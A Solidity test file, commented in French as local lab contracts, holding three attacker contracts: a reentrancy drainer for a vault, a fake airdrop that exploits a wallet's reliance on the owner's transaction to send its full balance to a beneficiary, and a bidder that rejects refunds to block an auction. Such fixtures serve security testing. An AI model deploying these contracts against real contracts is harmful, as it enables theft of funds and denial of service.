// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

// Contrats de laboratoire : ils ne servent qu'a verifier les contrats de ce depot, en local.

interface IVault {
    function deposit() external payable;
    function withdrawAll() external;
}

interface IWallet {
    function transferTo(address payable to, uint256 amount) external;
}

interface IAuction {
    function bid() external payable;
}

/// @dev Depose puis rappelle withdrawAll() depuis receive() tant que le vault peut payer.
contract ReentrantDepositor {
    IVault public immutable vault;
    uint256 public stake;

    constructor(IVault vault_) {
        vault = vault_;
    }

    function run() external payable {
        stake = msg.value;
        vault.deposit{value: msg.value}();
        vault.withdrawAll();
    }

    receive() external payable {
        if (address(vault).balance >= stake) vault.withdrawAll();
    }
}

/// @dev Faux airdrop : profite de la transaction du proprietaire pour appeler son wallet.
contract FakeAirdrop {
    IWallet public immutable wallet;
    address payable public immutable beneficiary;

    constructor(IWallet wallet_, address payable beneficiary_) {
        wallet = wallet_;
        beneficiary = beneficiary_;
    }

    function claim() external {
        wallet.transferTo(beneficiary, address(wallet).balance);
    }
}

/// @dev Encherit mais refuse tout ETH entrant (ni receive ni fallback).
contract RejectingBidder {
    function placeBid(IAuction auction) external payable {
        auction.bid{value: msg.value}();
    }
}
